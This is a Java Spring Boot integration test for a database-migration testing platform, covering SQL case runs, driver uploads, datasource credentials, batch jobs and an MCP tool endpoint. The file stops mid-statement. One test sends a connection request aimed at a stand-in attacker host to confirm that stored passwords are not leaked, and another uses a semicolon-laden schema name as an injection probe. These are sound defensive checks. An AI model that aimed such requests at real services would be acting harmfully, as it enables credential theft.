package com.dbmigration.tester;

import static com.dbmigration.tester.util.JsonUtil.*;
import static org.junit.jupiter.api.Assertions.*;

import com.dbmigration.tester.config.DataDirInitializer;
import com.dbmigration.tester.config.MigrationProperties;
import com.dbmigration.tester.engine.SqlExecutionEngine;
import com.dbmigration.tester.mcp.McpBridgeService;
import com.dbmigration.tester.report.ReportService;
import com.dbmigration.tester.service.HttpTestService;
import com.dbmigration.tester.service.StateService;
import com.dbmigration.tester.service.TaskService;
import com.dbmigration.tester.util.CryptoService;
import com.google.gson.JsonArray;
import com.google.gson.JsonObject;
import com.sun.net.httpserver.HttpServer;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.net.InetSocketAddress;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.security.SecureRandom;
import java.sql.Connection;
import java.sql.DriverManager;
import java.sql.Statement;
import java.util.Arrays;
import java.util.Base64;
import java.util.Collections;
import java.util.List;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import org.eclipse.jgit.api.Git;
import org.junit.jupiter.api.AfterAll;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.SpringApplication;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.boot.test.web.client.TestRestTemplate;
import org.springframework.boot.test.web.server.LocalServerPort;
import org.springframework.http.HttpEntity;
import org.springframework.http.HttpHeaders;
import org.springframework.http.HttpMethod;
import org.springframework.http.HttpStatus;
import org.springframework.http.MediaType;
import org.springframework.http.ResponseEntity;
import org.springframework.test.annotation.DirtiesContext;
import org.springframework.test.context.DynamicPropertyRegistry;
import org.springframework.test.context.DynamicPropertySource;

@SpringBootTest(webEnvironment = SpringBootTest.WebEnvironment.RANDOM_PORT)
@DirtiesContext(classMode = DirtiesContext.ClassMode.AFTER_CLASS)
class PlatformIntegrationTest {

    private static Path tempRoot;

    @DynamicPropertySource
    static void registerProps(DynamicPropertyRegistry registry) throws Exception {
        tempRoot = Files.createTempDirectory("dmt-spring-it-");
        Path dataDir = tempRoot.resolve("data").toAbsolutePath().normalize();
        registry.add("migration.data-dir", () -> dataDir.toString());
    }

    @AfterAll
    static void releaseLock() {
        DataDirInitializer.releaseLock();
    }

    @LocalServerPort
    private int port;

    @Autowired
    private TestRestTemplate restTemplate;

    @Autowired
    private StateService stateService;

    @Autowired
    private SqlExecutionEngine sqlExecutionEngine;

    @Autowired
    private TaskService taskService;

    @Autowired
    private HttpTestService httpTestService;

    @Autowired
    private ReportService reportService;

    @Autowired
    private McpBridgeService mcpBridgeService;

    private String baseUrl() {
        return "http://127.0.0.1:" + port;
    }

    private JsonObject postApi(String path, JsonObject body) {
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON);
        ResponseEntity<String> resp =
                restTemplate.exchange(
                        baseUrl() + "/api/" + path,
                        HttpMethod.POST,
                        new HttpEntity<String>(G.toJson(body), headers),
                        String.class);
        assertEquals(HttpStatus.OK, resp.getStatusCode(), "API failed: " + path + " -> " + resp.getBody());
        return parse(resp.getBody());
    }

    private void verifyDraftWorkflow(HttpHeaders headers, JsonObject left, JsonObject right)
            throws Exception {
        for (JsonObject ds : new JsonObject[] {left, right}) {
            ds.addProperty("schema", "bad;schema");
            assertThrows(IllegalArgumentException.class, () -> stateService.saveItem("sources", ds));
            ds.addProperty("schema", "demo");
            stateService.saveItem("sources", ds);
            assertEquals("demo", s(stateService.getItem("sources", s(ds, "id")), "schema"));
        }
        String sql = "SELECT a.id FROM sample_row a WHERE a.id=#{id} AND EXISTS "
                + "(SELECT 1 FROM sample_row b WHERE b.id=a.id AND b.label='A AND B')";
        JsonObject original = stateService.saveItem("cases", jo("name", "nested", "service", "Example_Orders",
                "oldScript", sql, "newScript", sql, "source", s(left, "id"), "target", s(right, "id"),
                "params", jo(), "pending", true, "status", "待验证"));
        String cid = s(original, "id");
        JsonObject page = callMcpTool(headers, "get_pending_cases", jo("service", "orders", "limit", 1));
        assertEquals(cid, s(arr(page, "items").get(0).getAsJsonObject(), "caseId"));
        JsonObject metadata = callMcpTool(headers, "get_table_metadata", jo("caseId", cid, "table", "sample_row", "mode", "full"));
        assertEquals("demo", s(callMcpTool(headers, "get_case_detail", jo("caseId", cid)), "sourceSchema"));
        assertEquals(2, arr(obj(metadata, "target"), "columns").size());
        JsonObject draft = callMcpTool(headers, "generate_test_parameters", jo("caseId", cid));
        assertTrue(b(draft, "readyToRun"), draft.toString());
        String draftId = s(draft, "draftId");
        assertFalse(draftId.isEmpty());
        assertEquals(cid, draftId);
        assertEquals(7, n(obj(stateService.getItem("cases", draftId), "params"), "id", -1));
        assertEquals("执行通过", s(callMcpTool(headers, "run_select_tests", jo("caseId", draftId)), "status"));
        assertFalse(b(stateService.getItem("cases", cid), "pending"));
        String listSql = "<script>SELECT id FROM sample_row WHERE label='A AND B' "
                + "<if test='accList != null and accList.size() > 0'> AND id IN "
                + "<foreach collection='accList' item='acc' open='(' separator=',' close=')'>"
                + "#{acc}</foreach></if></script>";
        JsonObject listCase = original.deepCopy();
        listCase.remove("id");
        listCase.addProperty("oldScript", listSql);
        listCase.addProperty("newScript", listSql);
        String listId = s(stateService.saveItem("cases", listCase), "id");
        JsonObject sampled = callMcpTool(headers, "generate_test_parameters", jo("caseId", listId));
        assertTrue(b(sampled, "readyToRun"), sampled.toString());
        assertEquals("[7]", arr(obj(stateService.getItem("cases", listId), "params"), "accList").toString());
        JsonObject window = original.deepCopy();
        window.remove("id");
        String range = "SELECT row_id FROM events WHERE day_key BETWEEN #{TRS_DATE_MIN} AND #{TRS_DATE_MAX}";
        window.addProperty("oldScript", range);
        window.addProperty("newScript", range);
        String windowId = s(stateService.saveItem("cases", window), "id");
        assertTrue(b(callMcpTool(headers, "generate_test_parameters", jo("caseId", windowId)), "readyToRun"));
        JsonObject bounds = obj(stateService.getItem("cases", windowId), "params");
        assertEquals("20240229", s(bounds, "TRS_DATE_MIN"));
        assertEquals("20240302", s(bounds, "TRS_DATE_MAX"));
        String nested = "SELECT a.id FROM sample_row a WHERE /* keep filters */ a.label='A AND B' "
                + "AND EXISTS (SELECT 1 FROM events e WHERE e.row_id=a.id AND e.event_day=#{day})";
        JsonObject dated = original.deepCopy();
        dated.remove("id");
        dated.addProperty("oldScript", nested);
        dated.addProperty("newScript", nested);
        String datedId = s(stateService.saveItem("cases", dated), "id");
        JsonObject datedDraft = callMcpTool(headers, "generate_test_parameters", jo("caseId", datedId));
        assertTrue(b(datedDraft, "readyToRun"), datedDraft.toString());
        JsonObject values = obj(stateService.getItem("cases", s(datedDraft, "draftId")), "params");
        assertEquals("date", s(obj(values, "day"), "$type"));
        assertFalse(datedDraft.toString().contains("2022-03-04"));
        JsonObject missing = original.deepCopy();
        missing.remove("id");
        missing.addProperty("oldScript", sql + " AND a.id=99");
        String missingId = s(stateService.saveItem("cases", missing), "id");
        JsonObject noHit = callMcpTool(headers, "generate_test_parameters", jo("caseId", missingId));
        assertFalse(b(noHit, "readyToRun"));
        assertFalse(noHit.has("draftId"));
        assertFalse(s(noHit, "nextHint").isEmpty());
        JsonObject args = jo("caseId", cid, "values", jo("id", 7));
        String single = s(callMcpTool(headers, "update_test_cases", args), "draftId");
        assertEquals(draftId, single);
        JsonObject copy = stateService.getItem("cases", single);
        copy.remove("id");
        copy.remove("baseCaseId");
        String legacy = s(stateService.saveItem("cases", copy), "id");
        JsonObject saved = stateService.getItem("cases", single);
        assertTrue(b(saved, "pending"));
        assertEquals("执行通过", s(postApi("run", saved), "status"));
        assertFalse(b(stateService.getItem("cases", single), "pending"));
        assertThrows(IllegalArgumentException.class, () -> stateService.updateCaseParams(original, original));
        JsonObject job = postApi("start", jo("type", "执行", "ids",
                Arrays.asList(single, legacy, missingId)));
        JsonObject snapshot = jo();
        for (int i = 0; i < 100; i++) {
            snapshot = obj(postApi("logs", jo("id", s(job, "id"))), "task");
            if ("完成".equals(s(snapshot, "state"))) break;
            Thread.sleep(100);
        }
        assertEquals(2, n(snapshot, "passed", -1), snapshot.toString());
        assertEquals(1, n(snapshot, "skipped", -1));
        assertFalse(b(stateService.getItem("cases", legacy), "pending"));
        String auto = id(), noArgs = id();
        String lookup = "SELECT id FROM sample_row WHERE id=#{id} AND label='A AND B'";
        String empty = "SELECT id FROM sample_row WHERE label='NONE'";
        JsonArray imported = taskService.importScanCases(jo("items", Arrays.asList(
                jo("id", auto, "name", "auto", "oldScript", lookup, "newScript", lookup,
                        "source", s(left, "id"), "target", s(right, "id"), "params", jo()),
                jo("id", noArgs, "name", "empty", "oldScript", empty, "newScript", empty,
                        "source", s(left, "id"), "target", s(right, "id"), "params", jo()))));
        assertEquals(2, imported.size());
        assertEquals(0, taskService.importScanCases(jo("items", Arrays.asList(jo("id", auto)))).size());
        JsonObject narrow = postApi("cases/query", jo("filter", "imported", "importedIds", Arrays.asList(auto)));
        assertEquals(1, n(narrow, "total", -1));
        assertEquals(auto, s(arr(narrow, "items").get(0).getAsJsonObject(), "id"));
        assertEquals(0, n(postApi("cases/query", jo("filter", "imported")), "total", -1));
        assertEquals("待 DevAgent 补充", s(stateService.getItem("cases", auto), "status"));
        assertFalse(b(stateService.getItem("cases", noArgs), "pending"));
        JsonObject autoTask = postApi("start", jo("type", "执行", "autoSample", true,
                "ids", Arrays.asList(auto, noArgs)));
        for (int i = 0; i < 100; i++) {
            snapshot = obj(postApi("logs", jo("id", s(autoTask, "id"))), "task");
            if ("完成".equals(s(snapshot, "state"))) break;
            Thread.sleep(100);
        }
        assertEquals(1, n(snapshot, "passed", -1), snapshot.toString());
        assertEquals(1, n(snapshot, "empty", -1), snapshot.toString());
        assertEquals(7, n(obj(stateService.getItem("cases", auto), "params"), "id", -1));
        JsonObject accepted = callMcpTool(headers, "validate_test_parameters",
                jo("caseId", noArgs, "values", jo(), "allowEmpty", true, "runImmediately", true));
        assertTrue(s(accepted, "diagnosis").contains("label"), accepted.toString());
        assertEquals("空结果一致", s(obj(accepted, "run"), "status"));
        assertFalse(b(stateService.getItem("cases", cid), "pending"));
    }

    private JsonObject originalWithDifferentParams(JsonObject original) {
        JsonObject edited = original.deepCopy();
        edited.add("params", jo("id", 7));
        return edited;
    }

    @Test
    void deleteSelectionIsAtomic() throws Exception {
        String a = s(stateService.saveItem("cases", jo("name", "remove-a")), "id");
        String z = s(stateService.saveItem("cases", jo("name", "remove-z")), "id");
        assertThrows(IllegalArgumentException.class, () -> stateService.deleteCases(
                arr(jo("ids", Arrays.asList(a, "nonexistent")), "ids")));
        assertEquals(a, s(stateService.getItem("cases", a), "id"));
        postApi("cases/delete", jo("ids", Arrays.asList(a, a, z)));
        assertThrows(IllegalArgumentException.class, () -> stateService.getItem("cases", a));
        assertThrows(IllegalArgumentException.class, () -> stateService.getItem("cases", z));
    }

    private void initH2(String url) throws Exception {
        try (Connection c = DriverManager.getConnection(url, "sa", "");
                Statement st = c.createStatement()) {
            st.execute("CREATE SCHEMA demo");
            st.execute("CREATE TABLE demo.sample_row(id INT PRIMARY KEY, label VARCHAR(40))");
            st.execute("INSERT INTO demo.sample_row VALUES(7,'A AND B'),(9,'ignored')");
            st.execute("CREATE TABLE demo.events(row_id INT, event_day DATE)");
            st.execute("INSERT INTO demo.events VALUES (7, DATE '2022-03-04')");
            st.execute("ALTER TABLE demo.events ADD day_key VARCHAR(8) DEFAULT '20240301'");
            st.execute("CREATE TABLE dept(id INT PRIMARY KEY, code VARCHAR(20))");
            st.execute("CREATE TABLE users(id INT PRIMARY KEY, dept_id INT, name VARCHAR(40), status INT)");
            st.execute("INSERT INTO dept VALUES(1,'D001'),(2,'D002')");
            st.execute("INSERT INTO users VALUES(10,1,'Alice',0),(20,2,'Bob',1)");
        }
    }

    @Test
    void fullEndToEndWorkflowWithIntranetOpenModeVerified() throws Exception {
        // 1. Direct open access without any token header + built-in Oracle/openGauss drivers exist
        if (PlatformIntegrationTest.class.getResource("/static/index.html") != null) {
            ResponseEntity<String> indexResp = restTemplate.getForEntity(baseUrl() + "/", String.class);
            assertEquals(HttpStatus.OK, indexResp.getStatusCode());
            assertNotNull(indexResp.getBody());
            String rootCache = indexResp.getHeaders().getCacheControl();
            assertNotNull(rootCache, "Root index must include Cache-Control header");
            assertTrue(rootCache.contains("no-cache"), "Root index must set no-cache: " + rootCache);

            ResponseEntity<String> indexHtmlResp =
                    restTemplate.getForEntity(baseUrl() + "/index.html", String.class);
            assertEquals(HttpStatus.OK, indexHtmlResp.getStatusCode());
            String indexHtmlCache = indexHtmlResp.getHeaders().getCacheControl();
            assertNotNull(indexHtmlCache);
            assertTrue(indexHtmlCache.contains("no-cache"), "/index.html must set no-cache: " + indexHtmlCache);

            Matcher assetMatcher = Pattern.compile("(/assets/[^\"'\\s>]+)").matcher(indexHtmlResp.getBody());
            if (assetMatcher.find()) {
                String assetPath = assetMatcher.group(1);
                ResponseEntity<String> assetResp =
                        restTemplate.getForEntity(baseUrl() + assetPath, String.class);
                assertEquals(HttpStatus.OK, assetResp.getStatusCode(), "Asset fetch failed: " + assetPath);
                String assetCache = assetResp.getHeaders().getCacheControl();
                assertNotNull(assetCache, "/assets/** must include Cache-Control");
                assertTrue(assetCache.contains("public"), "Expected public cache header: " + assetCache);
                assertTrue(assetCache.contains("max-age=31536000"), "Expected 1-year max-age: " + assetCache);
                assertTrue(assetCache.contains("immutable"), "Expected immutable directive: " + assetCache);
            }
        }

        // 1b. GET on POST-only REST endpoint returns 405 Method Not Allowed; bad JSON field types return clear 400
        ResponseEntity<String> methodNotAllowed =
                restTemplate.getForEntity(baseUrl() + "/api/state", String.class);
        assertEquals(HttpStatus.METHOD_NOT_ALLOWED, methodNotAllowed.getStatusCode());
        assertNotNull(methodNotAllowed.getHeaders().getFirst(HttpHeaders.ALLOW));

        HttpHeaders jsonHeaders = new HttpHeaders();
        jsonHeaders.setContentType(MediaType.APPLICATION_JSON);
        ResponseEntity<String> badIdType =
                restTemplate.exchange(
                        baseUrl() + "/api/record",
                        HttpMethod.POST,
                        new HttpEntity<String>("{\"id\":{}}", jsonHeaders),
                        String.class);
        assertEquals(HttpStatus.BAD_REQUEST, badIdType.getStatusCode());
        assertTrue(s(parse(badIdType.getBody()), "error").contains("字段类型无效: id"), badIdType.getBody());

        ResponseEntity<String> badPendingType =
                restTemplate.exchange(
                        baseUrl() + "/api/cases/query",
                        HttpMethod.POST,
                        new HttpEntity<String>("{\"pending\":{}}", jsonHeaders),
                        String.class);
        assertEquals(HttpStatus.BAD_REQUEST, badPendingType.getStatusCode());
        assertTrue(s(parse(badPendingType.getBody()), "error").contains("字段类型无效: pending"), badPendingType.getBody());

        JsonObject initialState = postApi("state", new JsonObject());
        assertEquals("0.10.0", s(initialState, "version"));
        JsonObject initialMeta = postApi("meta", new JsonObject());
        assertEquals("0.10.0", s(initialMeta, "version"));
        assertTrue(initialMeta.has("drivers") && initialMeta.get("drivers").isJsonArray());
        assertTrue(initialMeta.has("sources") && initialMeta.get("sources").isJsonArray());
        assertTrue(initialMeta.has("stats") && initialMeta.get("stats").isJsonObject());
        assertTrue(initialMeta.has("recentRuns") && initialMeta.get("recentRuns").isJsonArray());
        assertTrue(initialMeta.has("services") && initialMeta.get("services").isJsonArray());
        assertTrue(initialMeta.has("caseOptions") && initialMeta.get("caseOptions").isJsonArray());
        assertFalse(initialMeta.has("runs"), "/api/meta must not return full runs array");
        assertFalse(initialMeta.has("cases"), "/api/meta must not return full cases array");
        JsonArray initialDrivers = arr(initialState, "drivers");
        boolean hasOracle = false;
        boolean hasOpenGauss = false;
        for (int i = 0; i < initialDrivers.size(); i++) {
            String cls = s(initialDrivers.get(i).getAsJsonObject(), "class");
            if ("oracle.jdbc.OracleDriver".equals(cls)) hasOracle = true;
            if ("org.opengauss.Driver".equals(cls)) hasOpenGauss = true;
        }
        assertTrue(hasOracle, "Built-in Oracle JDBC driver (ojdbc8) should be auto-registered");
        assertTrue(hasOpenGauss, "Built-in openGauss JDBC driver should be auto-registered");
        assertThrows(
                IllegalArgumentException.class,
                () -> stateService.deleteItem("drivers", "builtin-oracle-ojdbc8"));

        // 2. Upload H2 driver with URI-encoded Chinese filename (NO X-Trusted header required!)
        Path h2Jar = Paths.get("versions/v0.2.1-reconstructed/lib/h2-2.2.224.jar").toAbsolutePath();
        assertTrue(Files.exists(h2Jar), "Reference H2 jar missing at " + h2Jar);
        byte[] jarBytes = Files.readAllBytes(h2Jar);
        HttpHeaders upHeaders = new HttpHeaders();
        upHeaders.set("X-Driver-Name", URLEncoder.encode("集成测试驱动-h2.jar", "UTF-8"));
        upHeaders.set("X-Name-Encoding", "uri");
        upHeaders.set("X-Driver-Class", "org.h2.Driver");
        ResponseEntity<String> upResp =
                restTemplate.exchange(
                        baseUrl() + "/api/upload",
                        HttpMethod.POST,
                        new HttpEntity<byte[]>(jarBytes, upHeaders),
                        String.class);
        assertEquals(HttpStatus.OK, upResp.getStatusCode());
        JsonObject driver = parse(upResp.getBody());
        assertEquals("集成测试驱动-h2.jar", s(driver, "name"));

        // 2b. Orphan JAR cleanup when DB insert fails (driver name > 512 chars)
        Path driversDir = tempRoot.resolve("data").resolve("drivers");
        long jarsBeforeFailedUpload = Files.list(driversDir).count();
        String overlongName = repeatStr("a", 520) + ".jar";
        assertThrows(
                RuntimeException.class,
                () -> stateService.uploadDriver(overlongName, "org.h2.Driver", null, false, jarBytes));
        assertEquals(
                jarsBeforeFailedUpload,
                Files.list(driversDir).count(),
                "Failed driver DB insert must delete uploaded orphan JAR");

        // 3. Create dual H2 datasources via /api/save & verify connection + hidden password
        String oraUrl = "jdbc:h2:" + tempRoot.resolve("ora").toAbsolutePath();
        String gauUrl = "jdbc:h2:" + tempRoot.resolve("gau").toAbsolutePath();
        initH2(oraUrl);
        initH2(gauUrl);

        JsonObject savedState1 =
                postApi(
                        "save",
                        jo(
                                "type", "sources",
                                "compact", true,
                                "item",
                                        jo(
                                                "name", "OracleSim",
                                                "driver", s(driver, "id"),
                                                "role", "source",
                                                "url", oraUrl,
                                                "user", "sa",
                                                "password", "")));
        assertEquals("0.10.0", s(savedState1, "version"));
        assertTrue(savedState1.has("stats") && savedState1.has("recentRuns"));
        assertTrue(savedState1.has("services") && savedState1.has("caseOptions"));
        assertFalse(savedState1.has("runs"), "compact save must return lightweight meta without full runs array");
        assertFalse(savedState1.has("cases"), "compact save must return lightweight meta without full cases array");
        assertTrue(arr(savedState1, "sources").size() >= 1);
        JsonObject s1 = arr(savedState1, "sources").get(arr(savedState1, "sources").size() - 1).getAsJsonObject();
        assertFalse(s1.has("password"));
        assertFalse(s1.has("encrypted"));

        JsonObject s2 =
                stateService.saveItem(
                        "sources",
                        jo("name", "GaussSim", "driver", s(driver, "id"), "role", "target", "url", gauUrl, "user", "sa", "password", ""));

        JsonObject tc = postApi("testConnection", jo("id", s(s1, "id")));
        assertEquals("H2", s(tc, "product"));

        // 3b. Draft testConnection: empty {} routes to draft validation; changed endpoint blocks stored password fallback
        ResponseEntity<String> emptyTcResp =
                restTemplate.exchange(
                        baseUrl() + "/api/testConnection",
                        HttpMethod.POST,
                        new HttpEntity<String>("{}", jsonHeaders),
                        String.class);
        assertEquals(HttpStatus.BAD_REQUEST, emptyTcResp.getStatusCode());
        assertTrue(s(parse(emptyTcResp.getBody()), "error").contains("请选择已上传的驱动"), emptyTcResp.getBody());

        String secretH2Url = "jdbc:h2:mem:cred_guard_it;DB_CLOSE_DELAY=-1";
        try (Connection rawSec = DriverManager.getConnection(secretH2Url, "sa", "topSecret99")) {
            assertFalse(rawSec.isClosed());
        }
        JsonObject secretSrc =
                stateService.saveItem(
                        "sources",
                        jo(
                                "name", "CredGuardSrc",
                                "driver", s(driver, "id"),
                                "role", "source",
                                "url", secretH2Url,
                                "user", "sa",
                                "password", "topSecret99"));
        // Same endpoint with empty password -> succeeds via fallback
        JsonObject sameEndpointTc =
                postApi(
                        "testConnection",
                        jo(
                                "id", s(secretSrc, "id"),
                                "driver", s(driver, "id"),
                                "url", secretH2Url + ";MODE=Regular",
                                "user", "sa",
                                "password", ""));
        assertEquals("连接成功", s(sameEndpointTc, "message"));
        // Changed endpoint/scheme with empty password -> MUST reject credential exfiltration
        ResponseEntity<String> exfilResp =
                restTemplate.exchange(
                        baseUrl() + "/api/testConnection",
                        HttpMethod.POST,
                        new HttpEntity<String>(
                                G.toJson(
                                        jo(
                                                "id", s(secretSrc, "id"),
                                                "driver", s(driver, "id"),
                                                "url", "jdbc:postgresql://attacker.local:5432/evil",
                                                "user", "sa",
                                                "password", "")),
                                jsonHeaders),
                        String.class);
        assertEquals(HttpStatus.BAD_REQUEST, exfilResp.getStatusCode());
        assertTrue(
                s(parse(exfilResp.getBody()), "error").contains("请重新输入密码"),
                "Expected credential-change guard error: " + exfilResp.getBody());
        stateService.deleteItem("sources", s(secretSrc, "id"));

        // 4. SELECT matching -> 执行通过
        JsonObject passCase =
                stateService.saveItem(
                        "cases",
                        jo(
                                "name", "select-pass",
                                "service", "core-svc",
                                "source", s(s1, "id"),
                                "target", s(s2, "id"),
                                "oldScript", "SELECT id, name FROM users WHERE id=#{id}",
                                "newScript", "SELECT id, name FROM users WHERE id=#{id}",
                                "params", jo("id", jo("$type", "decimal", "value", "10")),
                                "status", "参数已就绪",
                                "pending", false));
        JsonObject passRun = postApi("run", passCase);
        assertEquals("执行通过", s(passRun, "status"));

        // 5. Issue #4 fix: SELECT with row-count diff -> 数据差异 (NOT 执行通过!)
        JsonObject diffCase =
                stateService.saveItem(
                        "cases",
                        jo(
                                "name", "select-diff",
                                "service", "core-svc",
                                "source", s(s1, "id"),
                                "target", s(s2, "id"),
                                "oldScript", "SELECT id, name FROM users ORDER BY id",
                                "newScript", "SELECT id, name FROM users WHERE id<>10 ORDER BY id",
                                "params", new JsonObject(),
                                "status", "参数已就绪",
                                "pending", false));
        JsonObject diffRun = postApi("run", diffCase);
        assertEquals("数据差异", s(diffRun, "status"), "Row-count mismatch must be marked 数据差异, not 执行通过");

        // 5b. Open POST to /api/meta, /api/cases/query (with attached lastRun) and /api/runs/query
        JsonObject populatedMeta = postApi("meta", new JsonObject());
        assertEquals("0.10.0", s(populatedMeta, "version"));
        assertTrue(arr(populatedMeta, "drivers").size() >= 2);
        assertTrue(arr(populatedMeta, "sources").size() >= 2);
        assertTrue(n(obj(populatedMeta, "stats"), "caseCount", 0) >= 2);
        assertTrue(n(obj(populatedMeta, "stats"), "runCount", 0) >= 2);
        assertTrue(arr(populatedMeta, "recentRuns").size() >= 2);
        assertTrue(arr(populatedMeta, "services").size() >= 1);
        assertTrue(arr(populatedMeta, "caseOptions").size() >= 2);
        assertFalse(populatedMeta.has("runs"));

        JsonObject casesPage = postApi("cases/query", jo("service", "core-svc", "offset", 0, "limit", 10));
        assertTrue(n(casesPage, "total", 0) >= 2);
        JsonArray queriedCases = arr(casesPage, "items");
        assertTrue(queriedCases.size() >= 2);
        boolean verifiedPassLastRun = false;
        boolean verifiedDiffLastRun = false;
        for (int i = 0; i < queriedCases.size(); i++) {
            JsonObject cItem = queriedCases.get(i).getAsJsonObject();
            String cid = s(cItem, "id");
            if (cid.equals(s(passCase, "id"))) {
                assertTrue(cItem.has("lastRun") && cItem.get("lastRun").isJsonObject(), "passCase must include lastRun");
                JsonObject lr = obj(cItem, "lastRun");
                assertEquals(s(passRun, "id"), s(lr, "id"));
                assertEquals("执行通过", s(lr, "status"));
                verifiedPassLastRun = true;
            } else if (cid.equals(s(diffCase, "id"))) {
                assertTrue(cItem.has("lastRun") && cItem.get("lastRun").isJsonObject(), "diffCase must include lastRun");
                JsonObject lr = obj(cItem, "lastRun");
                assertEquals(s(diffRun, "id"), s(lr, "id"));
                assertEquals("数据差异", s(lr, "status"));
                verifiedDiffLastRun = true;
            }
        }
        assertTrue(verifiedPassLastRun, "Expected passCase with attached lastRun in /api/cases/query");
        assertTrue(verifiedDiffLastRun, "Expected diffCase with attached lastRun in /api/cases/query");

        JsonObject runsPage = postApi("runs/query", jo("caseId", s(passCase, "id"), "offset", 0, "limit", 10));
        assertTrue(n(runsPage, "total", 0) >= 1);
        assertTrue(arr(runsPage, "items").size() >= 1);

        JsonObject latestPage = postApi("runs/query", jo("latest", true, "limit", 200));
        assertTrue(n(latestPage,"total",0) >= 2);
        assertTrue(n(obj(latestPage,"counts"),"执行通过",0) >= 1);
        assertTrue(n(obj(latestPage,"counts"),"存在差异",0) >= 1);
        JsonArray reviewIds = new JsonArray();
        reviewIds.add(s(diffCase,"id"));
        postApi("cases/review", jo("ids", reviewIds, "decision", "确认不通过"));
        String exportedSummary = new String(reportService.generateReport("json",
                jo("ids", java.util.Arrays.asList(s(diffRun,"id")), "reportScope","selected",
                        "includeDecision",true)), java.nio.charset.StandardCharsets.UTF_8);
        assertTrue(exportedSummary.contains("确认不通过"));
        assertTrue(exportedSummary.contains("数据差异"));
        assertFalse(exportedSummary.contains("\"values\""));
        assertFalse(exportedSummary.contains("\"sql\""));
        postApi("cases/review", jo("ids",reviewIds,"decision","恢复"));

        // 6. Batch execution tally: passCase -> passed=1, diffCase -> review=1
        JsonArray ids = new JsonArray();
        ids.add(s(passCase, "id"));
        ids.add(s(diffCase, "id"));
        JsonObject job = postApi("start", jo("type", "执行", "ids", ids));
        JsonObject snap = null;
        for (int i = 0; i < 60; i++) {
            snap = obj(postApi("logs", jo("id", s(job, "id"))), "task");
            if ("完成".equals(s(snap, "state"))) break;
            Thread.sleep(100);
        }
        assertNotNull(snap);
        assertEquals("完成", s(snap, "state"));
        assertEquals(1, n(snap, "passed", -1));
        assertEquals(1, n(snap, "review", -1));

        // Task delete works on completed task
        postApi("task/delete", jo("id", s(job, "id")));

        // 7. Zero-affected DML forced rollback guard
        JsonObject dmlReq =
                jo(
                        "id", s(passCase, "id"),
                        "name", "zero-dml",
                        "source", s(s1, "id"),
                        "target", s(s2, "id"),
                        "oldScript", "UPDATE users SET status=#{status} WHERE id=#{id}",
                        "newScript", "UPDATE users SET status=#{status} WHERE id=#{id}",
                        "params", jo("status", 1, "id", 99999),
                        "confirmWrite", true,
                        "commit", true);
        JsonObject dmlRun = postApi("run", dmlReq);
        assertFalse(b(dmlRun, "oracleCommitted"));
        assertFalse(b(dmlRun, "gaussCommitted"));
        assertTrue(s(dmlRun, "status").contains("已回滚"));

        verifyBatchDmlReport(dmlReq);

        // 8. HTTP PATCH native support + /api/apiBatchRun (open mode)
        HttpServer mockHttp = HttpServer.create(new InetSocketAddress("127.0.0.1", 0), 0);
        mockHttp.createContext(
                "/patch-test",
                ex -> {
                    byte[] out = ("{\"method\":\"" + ex.getRequestMethod() + "\"}").getBytes(StandardCharsets.UTF_8);
                    ex.sendResponseHeaders(200, out.length);
                    ex.getResponseBody().write(out);
                    ex.close();
                });
        mockHttp.start();
        try {
            String mockBase = "http://127.0.0.1:" + mockHttp.getAddress().getPort();
            JsonObject apiItem =
                    stateService.saveItem(
                            "apis",
                            jo(
                                    "method", "PATCH",
                                    "path", "/patch-test",
                                    "oracleBase", mockBase,
                                    "gaussBase", mockBase,
                                    "headers", new JsonObject(),
                                    "body", "{\"a\":1}"));
            JsonObject apiRun = postApi("apiRun", jo("id", s(apiItem, "id")));
            assertEquals("响应一致", s(apiRun, "status"));

            JsonArray batchApiIds = new JsonArray();
            batchApiIds.add(s(apiItem, "id"));
            JsonObject apiBatchResp = postApi("apiBatchRun", jo("ids", batchApiIds));
            assertEquals(1, n(apiBatchResp, "total", -1));
            assertEquals(1, n(apiBatchResp, "passed", -1));
            assertEquals(0, n(apiBatchResp, "failed", -1));
            JsonObject latest = obj(obj(postApi("meta", new JsonObject()), "apiLastRuns"), s(apiItem, "id"));
            assertEquals("响应一致", s(latest, "status"));
            assertEquals(s(arr(apiBatchResp, "results").get(0).getAsJsonObject(), "id"), s(latest, "id"));
            assertFalse(latest.has("oracle"));
        } finally {
            mockHttp.stop(0);
        }

        // 9. MCP V2 (128k-optimized) in direct intranet open mode — NO Bearer token required!
        postApi("mcp/settings", jo("enabled", true, "maxResponseChars", 12000));
        HttpHeaders mcpHeaders = new HttpHeaders();
        mcpHeaders.setContentType(MediaType.APPLICATION_JSON);

        // 9a. initialize + MCP-Protocol-Version header (direct open POST without Authorization)
        ResponseEntity<String> mcpResp =
                restTemplate.exchange(
                        baseUrl() + "/mcp",
                        HttpMethod.POST,
                        new HttpEntity<String>(
                                G.toJson(jo("jsonrpc", "2.0", "id", 1, "method", "initialize", "params", jo("protocolVersion", "2025-11-25"))),
                                mcpHeaders),
                        String.class);
        assertEquals(HttpStatus.OK, mcpResp.getStatusCode());
        assertEquals("2025-11-25", mcpResp.getHeaders().getFirst("MCP-Protocol-Version"));
        assertFalse(mcpResp.getBody().contains("\n  "), "MCP response must be compact JSON without pretty-print");
        JsonObject mcpResult = obj(parse(mcpResp.getBody()), "result");
        assertEquals("0.10.0", s(obj(mcpResult, "serverInfo"), "version"));

        // 9b. Malformed JSON -> JSON-RPC -32700 with id:null; GET -> 405 Allow; DELETE -> 204 NO_CONTENT
        ResponseEntity<String> parseErrResp =
                restTemplate.exchange(
                        baseUrl() + "/mcp",
                        HttpMethod.POST,
                        new HttpEntity<String>("{bad-json", mcpHeaders),
                        String.class);
        assertEquals(HttpStatus.OK, parseErrResp.getStatusCode());
        JsonObject parseErrBody = parse(parseErrResp.getBody());
        assertTrue(parseErrBody.has("id") && parseErrBody.get("id").isJsonNull());
        assertEquals(-32700, n(obj(parseErrBody, "error"), "code", 0));

        ResponseEntity<String> getMcpResp =
